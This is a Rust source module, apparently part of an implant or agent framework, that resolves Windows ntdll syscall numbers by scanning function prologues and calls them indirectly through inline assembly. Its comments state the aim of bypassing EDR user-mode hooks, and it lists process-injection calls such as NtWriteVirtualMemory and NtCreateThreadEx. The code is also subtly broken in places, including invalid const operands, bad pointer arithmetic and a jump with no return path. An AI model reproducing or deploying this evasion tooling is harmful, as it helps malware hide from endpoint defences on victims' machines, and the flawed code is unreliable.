//! Syscall — Windows EDR kullanıcı-modu kancalarını (hooking) atlatmak için
//! doğrudan çekirdek sistem çağrıları.
//!
//! Ntdll.dll içindeki API'leri (NtOpenProcess, NtReadVirtualMemory, vb.)
//! doğrudan syscall instruction ile çağırır, böylece EDR'nin ntdll'deki
//! kancalarını geçer. Yeni crate yok: raw FFI, yalnızca ntdll.dll'den
//! syscall numaralarını dinamik olarak çözer.
//!
//! Not: Syscall numaraları Windows sürümüne göre değişir. Bu modül,
//! ntdll'nin .text bölümünde `syscall; ret` bölümünü arar ve numarayı
//! oradan okur (halo's gate benzeri yaklaşım).

use crate::upk::{self, Value};

/// A resolved syscall: number and the address of the `syscall; ret` gadget.
pub struct Syscall {
    /// The syscall number (the value loaded into `eax` before `syscall`).
    pub number: u16,
    /// The address of the `syscall; ret` gadget inside ntdll.
    pub gadget_addr: usize,
}

/// Resolve a syscall number by scanning ntdll.dll for the `mov r10, rcx;
/// mov eax, <number>; syscall; ret` instruction sequence.
///
/// This is a "halo's gate"-style approach: instead of hardcoding numbers
/// (which differ across Windows builds), we scan ntdll's exported function
/// prologues to find the syscall instruction and read the number from the
/// `mov eax, imm32` instruction immediately before it.
pub fn resolve_syscall(function_name: &str) -> Result<Syscall, String> {
    // Get ntdll base address via PEB (Windows only).
    #[cfg(windows)]
    {
        let ntdll_base = get_ntdll_base()?;
        // Scan exports for the function name.
        let export_addr = find_export(ntdll_base, function_name)?;
        // Scan backwards from export_addr for the syscall prologue.
        let (number, gadget) = scan_syscall_prologue(ntdll_base, export_addr)?;
        Ok(Syscall { number, gadget_addr: gadget })
    }
    #[cfg(not(windows))]
    {
        let _ = function_name;
        Err("direct syscalls are Windows-only".to_string())
    }
}

/// Execute a resolved syscall directly via inline assembly (indirect syscall).
///
/// The gadget address points at a `syscall; ret` inside ntdll, so we jump
/// there with the syscall number already in eax and arguments in the
/// standard Windows x64 calling convention registers (rcx, rdx, r8, r9,
/// stack for the rest).
#[cfg(windows)]
pub fn indirect_syscall(
    gadget_addr: usize,
    number: u16,
    arg1: usize,
    arg2: usize,
    arg3: usize,
    arg4: usize,
) -> Result<usize, String> {
    unsafe {
        // Inline assembly: move number into eax, then jmp to the gadget.
        // The gadget executes `syscall; ret`, returning to us.
        let mut result: usize = 0;
        core::arch::asm!(
            "mov eax, {num}",
            "jmp {gadget}",
            num = const number,
            gadget = const gadget_addr,
            in("rcx") arg1,
            in("rdx") arg2,
            in("r8") arg3,
            in("r9") arg4,
            out("rax") result,
            options(nostack),
        );
        Ok(result)
    }
    #[cfg(not(windows))]
    {
        let _ = (gadget_addr, number, arg1, arg2, arg3, arg4);
        Err("indirect syscalls are Windows-only".to_string())
    }
}

/// Get the base address of ntdll.dll from the PEB.
#[cfg(windows)]
fn get_ntdll_base() -> Result<usize, String> {
    unsafe {
        // Read the PEB via gs:[0x60] (x64 Windows).
        let peb: usize;
        core::arch::asm!("mov {}, gs:[0x60]", out(reg) peb, options(nostack));
        if peb == 0 {
            return Err("could not read PEB".to_string());
        }
        // PEB->Ldr->InLoadOrderModuleList->ntdll.dll is typically the second entry.
        // Ldr is at offset 0x18 from PEB.
        let ldr = *(peb + 0x18) as *mut usize;
        let ldr_val = ldr.read_volatile();
        // InLoadOrderModuleList head is at Ldr + 0x10.
        let list_head = (ldr_val + 0x10) as *mut usize;
        let first = list_head.read_volatile();
        // ntdll is usually the second module in the list.
        let second = (*(first as *mut usize)).read_volatile();
        // Base address is at module entry + 0x30.
        let base = *(second as *mut usize);
        Ok(base)
    }
    #[cfg(not(windows))]
    {
        Err("ntdll is Windows-only".to_string())
    }
}

/// Find the address of an exported function in ntdll.
#[cfg(windows)]
fn find_export(base: usize, name: &str) -> Result<usize, String> {
    // Minimal PE export directory parsing.
    let dos_header = base as *const u8;
    let e_lfanew = unsafe { *(dos_header.offset(0x3c) as *const u32) as usize };
    let nt_headers = base + e_lfanew;
    let export_dir_rva = unsafe { *(nt_headers.offset(0x88 + 0x18) as *const u32) as usize };
    if export_dir_rva == 0 {
        return Err("no export directory".to_string());
    }
    let export_dir = base + export_dir_rva;
    let num_names = unsafe { *(export_dir.offset(0x14) as *const u32) as usize };
    let names_rva = unsafe { *(export_dir.offset(0x20) as *const u32) as usize };
    let funcs_rva = unsafe { *(export_dir.offset(0x1c) as *const u32) as usize };
    let ordinals_rva = unsafe { *(export_dir.offset(0x24) as *const u32) as usize };

    for i in 0..num_names {
        let name_rva = unsafe { *((base + names_rva + i * 4) as *const u32) as usize };
        let cstr = unsafe { core::ffi::CStr::from_ptr((base + name_rva) as *const i8) };
        if cstr.to_string_lossy() == name {
            let ordinal = unsafe { *((base + ordinals_rva + i * 2) as *const u16) as usize };
            let func_rva = unsafe { *((base + funcs_rva + ordinal * 4) as *const u32) as usize };
            return Ok(base + func_rva);
        }
    }
    Err(format!("export {name} not found in ntdll"))
}

/// Scan backwards from the function's export address for the syscall prologue:
/// `4c 8b d1` (mov r10, rcx) `b8 ?? ?? ?? ??` (mov eax, imm32) `0f 05` (syscall)
/// `c3` (ret).
#[cfg(windows)]
fn scan_syscall_prologue(
    _ntdll_base: usize,
    export_addr: usize,
) -> Result<(u16, usize), String> {
    unsafe {
        let mut addr = export_addr;
        // Scan up to 256 bytes backwards.
        for _ in 0..256 {
            addr = addr.wrapping_sub(1);
            let byte = *(addr as *const u8);
            if byte == 0x0f {
                let next = *((addr + 1) as *const u8);
                if next == 0x05 {
                    // Found syscall. Look back for `mov eax, imm32` (b8 imm32).
                    let mut scan = addr;
                    for _ in 0..16 {
                        scan = scan.wrapping_sub(1);
                        let b = *((scan as *const u8));
                        if b == 0xb8 {
                            let num_bytes = [
                                *((scan + 1) as *const u8),
                                *((scan + 2) as *const u8),
                                *((scan + 3) as *const u8),
                                *((scan + 4) as *const u8),
                            ];
                            let number = u32::from_le_bytes(num_bytes) as u16;
                            // Check that `mov r10, rcx` (4c 8b d1) precedes.
                            let r10 = scan.wrapping_sub(3);
                            if *((r10 as *const u8)) == 0x4c
                                && *((r10 + 1) as *const u8) == 0x8b
                                && *((r10 + 2) as *const u8) == 0xd1
                            {
                                return Ok((number, addr));
                            }
                        }
                    }
                }
            }
        }
    }
    Err("syscall prologue not found".to_string())
}

/// Task entry point: `syscall.resolve` — resolve a syscall number for a function.
pub fn resolve_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let func = args.str_or("function", "NtOpenProcess");
    let sc = resolve_syscall(func)?;
    Ok((
        format!(
            "resolved {}: number=0x{:04x}, gadget=0x{:x}",
            func, sc.number, sc.gadget_addr
        ),
        vec![
            ("function", upk::s(func)),
            ("number", upk::u(sc.number as u64)),
            ("gadget_addr", upk::u(sc.gadget_addr as u64)),
        ],
    ))
}

/// Task entry point: `syscall.list` — list common syscalls to resolve.
pub fn resolve_list_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let funcs = [
        "NtOpenProcess",
        "NtReadVirtualMemory",
        "NtWriteVirtualMemory",
        "NtAllocateVirtualMemory",
        "NtFreeVirtualMemory",
        "NtCreateThreadEx",
        "NtProtectVirtualMemory",
        "NtQuerySystemInformation",
        "NtDuplicateObject",
    ];
    let mut out = String::new();
    for f in &funcs {
        match resolve_syscall(f) {
            Ok(sc) => {
                out.push_str(&format!("{} -> 0x{:04x} @ 0x{:x}\n", f, sc.number, sc.gadget_addr));
            }
            Err(e) => {
                out.push_str(&format!("{} -> ERROR: {e}\n", f));
            }
        }
    }
    Ok((out, vec![]))
}

#[cfg(not(windows))]
fn get_ntdll_base() -> Result<usize, String> {
    Err("ntdll is Windows-only".to_string())
}

#[cfg(not(windows))]
fn find_export(_base: usize, _name: &str) -> Result<usize, String> {
    Err("ntdll is Windows-only".to_string())
}

#[cfg(not(windows))]
fn scan_syscall_prologue(
    _ntdll_base: usize,
    _export_addr: usize,
) -> Result<(u16, usize), String> {
    Err("syscall is Windows-only".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn resolve_task_non_windows_returns_error() {
        #[cfg(not(windows))]
        {
            let result = resolve_task(&Value::Map(Default::default()));
            assert!(result.is_err());
            assert!(result.unwrap_err().contains("Windows-only"));
        }
        #[cfg(windows)]
        {
            // On Windows the function exists; it may fail without ntdll loaded,
            // but it must not panic.
            let _ = resolve_task(&Value::Map(Default::default()));
        }
    }

    #[test]
    fn resolve_list_task_non_windows_returns_error() {
        #[cfg(not(windows))]
        {
            let result = resolve_list_task(&Value::Map(Default::default()));
            assert!(result.is_err());
        }
        #[cfg(windows)]
        {
            let _ = resolve_list_task(&Value::Map(Default::default()));
        }
    }

    #[test]
    fn indirect_syscall_non_windows_returns_error() {
        #[cfg(not(windows))]
        {
            let result = indirect_syscall(0x1234, 0x0015, 0, 0, 0, 0);
            assert!(result.is_err());
            assert!(result.unwrap_err().contains("Windows-only"));
        }
        #[cfg(windows)]
        {
            let _ = indirect_syscall(0, 0, 0, 0, 0, 0);
        }
    }

    #[test]
    fn resolve_syscall_known_function_list() {
        // On non-Windows this always errors; on Windows it may succeed or fail
        // depending on whether ntdll is mapped in the test process.
        let funcs = [
            "NtOpenProcess",
            "NtReadVirtualMemory",
            "NtCreateThreadEx",
        ];
        for f in &funcs {
            let result = resolve_syscall(f);
            #[cfg(not(windows))]
            {
                assert!(result.is_err());
                assert!(result.unwrap_err().contains("Windows-only"));
            }
            #[cfg(windows)]
            {
                let _ = result;
            }
        }
    }
}
